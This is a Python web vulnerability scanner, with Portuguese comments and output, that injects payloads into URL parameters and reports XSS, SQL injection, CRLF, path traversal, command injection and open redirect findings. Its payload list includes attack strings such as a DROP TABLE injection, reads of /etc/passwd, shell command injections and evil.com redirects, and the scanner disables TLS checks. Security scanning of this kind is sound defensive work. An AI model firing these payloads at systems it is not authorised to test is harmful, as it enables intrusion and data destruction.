#!/usr/bin/env python3
"""
VULNSCAN - Web Vulnerability Scanner
=====================================
Scanner de vulnerabilidades web que testa:
- XSS refletido (reflected)
- SQL Injection (error-based + boolean-based)
- CRLF Injection
- Path Traversal
- Command Injection
- Open Redirect
- Directory listing
- Missing security headers
"""

import urllib.request
import urllib.parse
import urllib.error
import ssl
import re
import argparse
import json
import time
from datetime import datetime


PAYLOADS = {
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "\"><script>alert(1)</script>",
        "javascript:alert(1)",
        "<svg onload=alert(1)>",
    ],
    "sqli": [
        "' OR '1'='1",
        "' OR '1'='1' --",
        "1' AND '1'='1",
        "1 UNION SELECT NULL--",
        "'; DROP TABLE users--",
        "1' OR '1'='1' UNION SELECT 1,2,3--",
        "admin'--",
    ],
    "crlf": [
        "%0d%0aSet-Cookie:evil=1",
        "%0d%0aLocation:https://evil.com",
    ],
    "path_traversal": [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\win.ini",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    ],
    "command_injection": [
        ";id",
        "|id",
        "`id`",
        "$(id)",
        ";cat /etc/passwd",
        "|whoami",
    ],
    "open_redirect": [
        "https://evil.com",
        "//evil.com",
        "/redirect?url=https://evil.com",
    ],
}


SQLI_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark after the character string",
    "mysql_fetch",
    "ORA-01756",
    "postgresql: ERROR",
    "sqlite3.OperationalError",
    "Microsoft SQL Server",
    "Syntax error in string in query expression",
    "valid MySQL result",
]

XSS_INDICATORS = [
    "<script>alert(1)</script>",
    "onerror=alert(1)",
    "<svg onload=alert(1)",
    "<img src=x onerror=alert(1)",
]


class VulnScanner:
    def __init__(self, target, timeout=10, delay=0.5):
        self.target = target if target.startswith("http") else f"http://{target}"
        self.timeout = timeout
        self.delay = delay
        self.ssl_ctx = ssl.create_default_context()
        self.ssl_ctx.check_hostname = False
        self.ssl_ctx.verify_mode = ssl.CERT_NONE
        self.results = []
        self.scanned_urls = 0

    def _request(self, url, method="GET", data=None):
        req = urllib.request.Request(
            url,
            headers={"User-Agent": "VulnScan/1.0"},
            data=data,
            method=method,
        )
        try:
            with urllib.request.urlopen(req, timeout=self.timeout, context=self.ssl_ctx) as resp:
                return resp.read().decode("utf-8", errors="replace"), resp.getcode(), dict(resp.headers)
        except urllib.error.HTTPError as e:
            return e.read().decode("utf-8", errors="replace"), e.code, dict(e.headers)
        except Exception as e:
            return None, None, None

    def _inject_param(self, url, param, payload):
        parsed = urllib.parse.urlparse(url)
        qs = urllib.parse.parse_qs(parsed.query)
        qs[param] = payload
        new_query = urllib.parse.urlencode({k: v[0] if isinstance(v, list) else v for k, v in qs.items()})
        return urllib.parse.urlunparse(parsed._replace(query=new_query))

    def _extract_params(self, url):
        parsed = urllib.parse.urlparse(url)
        if not parsed.query:
            return []
        return list(urllib.parse.parse_qs(parsed.query).keys())

    def _find_forms(self, html):
        if not html:
            return []
        forms = []
        form_pattern = re.findall(r'<form[^>]*action=["\']([^"\']*)["\'][^>]*>(.*?)</form>',
                                   html, re.IGNORECASE | re.DOTALL)
        for action, body in form_pattern:
            inputs = re.findall(r'<input[^>]*name=["\']([^"\']*)["\'][^>]*>', body, re.IGNORECASE)
            if inputs:
                forms.append({"action": action, "inputs": inputs})
        return forms

    def test_xss(self, url):
        params = self._extract_params(url)
        for param in params:
            for payload in PAYLOADS["xss"]:
                test_url = self._inject_param(url, param, payload)
                body, code, _ = self._request(test_url)
                self.scanned_urls += 1
                if body and any(ind in body for ind in XSS_INDICATORS):
                    return {"type": "XSS Refletido", "url": test_url, "param": param,
                            "payload": payload, "evidence": payload, "severity": "ALTO"}
                time.sleep(self.delay)
        return None

    def test_sqli(self, url):
        params = self._extract_params(url)
        for param in params:
            for payload in PAYLOADS["sqli"]:
                test_url = self._inject_param(url, param, payload)
                body, code, _ = self._request(test_url)
                self.scanned_urls += 1
                if body and any(err in body.lower() for err in SQLI_ERRORS):
                    return {"type": "SQL Injection (Error-based)", "url": test_url,
                            "param": param, "payload": payload,
                            "evidence": "Erro SQL exposto na resposta", "severity": "CRITICO"}

                normal_url = self._inject_param(url, param, "1")
                normal_body, _, _ = self._request(normal_url)
                true_url = self._inject_param(url, param, "1' AND '1'='1")
                true_body, _, _ = self._request(true_url)
                false_url = self._inject_param(url, param, "1' AND '1'='2")
                false_body, _, _ = self._request(false_url)
                self.scanned_urls += 3

                if true_body and false_body and normal_body:
                    if true_body == normal_body and false_body != normal_body:
                        return {"type": "SQL Injection (Boolean-based)", "url": test_url,
                                "param": param, "payload": "1' AND '1'='1",
                                "evidence": "Resposta muda com TRUE/FALSE", "severity": "CRITICO"}
                time.sleep(self.delay)
        return None

    def test_crlf(self, url):
        params = self._extract_params(url)
        for param in params:
            for payload in PAYLOADS["crlf"]:
                test_url = self._inject_param(url, param, payload)
                body, code, headers = self._request(test_url)
                self.scanned_urls += 1
                if headers and "evil" in str(headers).lower():
                    return {"type": "CRLF Injection", "url": test_url, "param": param,
                            "payload": payload, "evidence": "Header injetado na resposta",
                            "severity": "MEDIO"}
                time.sleep(self.delay)
        return None

    def test_path_traversal(self, url):
        params = self._extract_params(url)
        for param in params:
            for payload in PAYLOADS["path_traversal"]:
                test_url = self._inject_param(url, param, payload)
                body, code, _ = self._request(test_url)
                self.scanned_urls += 1
                if body and ("root:x:" in body or "[extensions]" in body.lower()):
                    return {"type": "Path Traversal", "url": test_url, "param": param,
                            "payload": payload, "evidence": "Arquivo do sistema exposto",
                            "severity": "CRITICO"}
                time.sleep(self.delay)
        return None

    def test_command_injection(self, url):
        params = self._extract_params(url)
        for param in params:
            for payload in PAYLOADS["command_injection"]:
                test_url = self._inject_param(url, param, payload)
                body, code, _ = self._request(test_url)
                self.scanned_urls += 1
                if body and ("uid=" in body and "gid=" in body):
                    return {"type": "Command Injection", "url": test_url, "param": param,
                            "payload": payload, "evidence": "Output de comando no corpo",
                            "severity": "CRITICO"}
                time.sleep(self.delay)
        return None

    def test_open_redirect(self, url):
        params = self._extract_params(url)
        redirect_params = [p for p in params if any(k in p.lower() for k in
                          ["url", "redirect", "next", "goto", "return", "dest"])]
        for param in redirect_params:
            for payload in PAYLOADS["open_redirect"]:
                test_url = self._inject_param(url, param, payload)
                body, code, headers = self._request(test_url)
                self.scanned_urls += 1
                if headers and "evil.com" in str(headers):
                    return {"type": "Open Redirect", "url": test_url, "param": param,
                            "payload": payload, "evidence": "Redirect para dominio externo",
                            "severity": "MEDIO"}
                time.sleep(self.delay)
        return None

    def test_security_headers(self, url):
        body, code, headers = self._request(url)
        self.scanned_urls += 1
        missing = []
        sec_headers = ["Strict-Transport-Security", "Content-Security-Policy",
                       "X-Frame-Options", "X-Content-Type-Options"]
        headers_lower = {k.lower(): v for k, v in (headers or {}).items()}
        for h in sec_headers:
            if h.lower() not in headers_lower:
                missing.append(h)
        if missing:
            return {"type": "Security Headers Ausentes", "url": url,
                    "param": None, "payload": None,
                    "evidence": f"Headers faltando: {', '.join(missing)}",
                    "severity": "BAIXO"}
        return None

    def test_directory_listing(self, url):
        body, code, _ = self._request(url)
        self.scanned_urls += 1
        if body and code == 200 and re.search(r"<title>Index of /", body):
            return {"type": "Directory Listing", "url": url, "param": None,
                    "payload": None, "evidence": "Listagem de diretorio habilitada",
                    "severity": "MEDIO"}
        return None

    def _find_links(self, html, base_url):
        if not html:
            return []
        links = re.findall(r'href=["\']([^"\']+)["\']', html, re.IGNORECASE)
        parsed = urllib.parse.urlparse(base_url)
        base = f"{parsed.scheme}://{parsed.netloc}"
        full_links = []
        for link in links:
            if link.startswith("http"):
                if link.startswith(base):
                    full_links.append(link)
            elif link.startswith("/"):
                full_links.append(base + link)
        return list(set(full_links))[:15]

    def scan(self, crawl=False):
        start = datetime.now()
        print(f"\n[+] Alvo: {self.target}")
        print(f"[+] Iniciando scan em {start.strftime('%H:%M:%S')}\n")

        urls_to_scan = [self.target]
        if crawl:
            body, _, _ = self._request(self.target)
            if body:
                found = self._find_links(body, self.target)
                urls_to_scan.extend(found)
                print(f"[+] Crawl encontrou {len(found)} links adicionais")

        urls_to_scan = list(set(urls_to_scan))
        tests = [
            self.test_xss, self.test_sqli, self.test_crlf,
            self.test_path_traversal, self.test_command_injection,
            self.test_open_redirect, self.test_security_headers,
            self.test_directory_listing,
        ]

        for url in urls_to_scan:
            print(f"[*] Testando: {url}")
            for test in tests:
                result = test(url)
                if result:
                    self.results.append(result)
                    sev = result["severity"]
                    icon = "!!!" if sev == "CRITICO" else "[!]" if sev == "ALTO" else "[*]"
                    print(f"  {icon} {result['type']} -> {result.get('param', '?')}")

        elapsed = (datetime.now() - start).total_seconds()
        print(f"\n[+] Scan concluido em {elapsed:.1f}s")
        print(f"[+] {self.scanned_urls} requisicoes enviadas")
        print(f"[+] {len(self.results)} vulnerabilidades encontradas\n")
        return self.results

    def print_report(self):
        if not self.results:
            print("[+] Nenhuma vulnerabilidade encontrada.")
            return

        sev_order = {"CRITICO": 0, "ALTO": 1, "MEDIO": 2, "BAIXO": 3}
        self.results.sort(key=lambda x: sev_order.get(x["severity"], 99))

        print("=" * 70)
        print("  RELATORIO DE VULNERABILIDADES")
        print("=" * 70)
        for i, r in enumerate(self.results, 1):
            print(f"\n  [{r['severity']}] #{i} - {r['type']}")
            print(f"  URL:      {r['url']}")
            if r.get("param"):
                print(f"  Param:    {r['param']}")
            if r.get("payload"):
                print(f"  Payload:  {r['payload']}")
            print(f"  Evidence: {r['evidence']}")
        print("\n" + "=" * 70)

        counts = {}
        for r in self.results:
            counts[r["severity"]] = counts.get(r["severity"], 0) + 1
        print(f"\n  Resumo:")
        for sev in ["CRITICO", "ALTO", "MEDIO", "BAIXO"]:
            if sev in counts:
                print(f"    {sev}: {counts[sev]}")
        print()


def main():
    parser = argparse.ArgumentParser(description="VULNSCAN - Web Vulnerability Scanner")
    parser.add_argument("target", help="URL alvo (ex: http://testphp.vulnweb.com)")
    parser.add_argument("--crawl", action="store_true", help="Crawlear paginas")
    parser.add_argument("--timeout", type=int, default=10)
    parser.add_argument("--delay", type=float, default=0.5, help="Delay entre requests")
    parser.add_argument("--json", action="store_true")
    args = parser.parse_args()

    scanner = VulnScanner(args.target, args.timeout, args.delay)
    results = scanner.scan(crawl=args.crawl)

    if args.json:
        print(json.dumps({"target": args.target, "results": results,
                          "total_requests": scanner.scanned_urls}, indent=2, ensure_ascii=False))
    else:
        scanner.print_report()


if __name__ == "__main__":
    main()
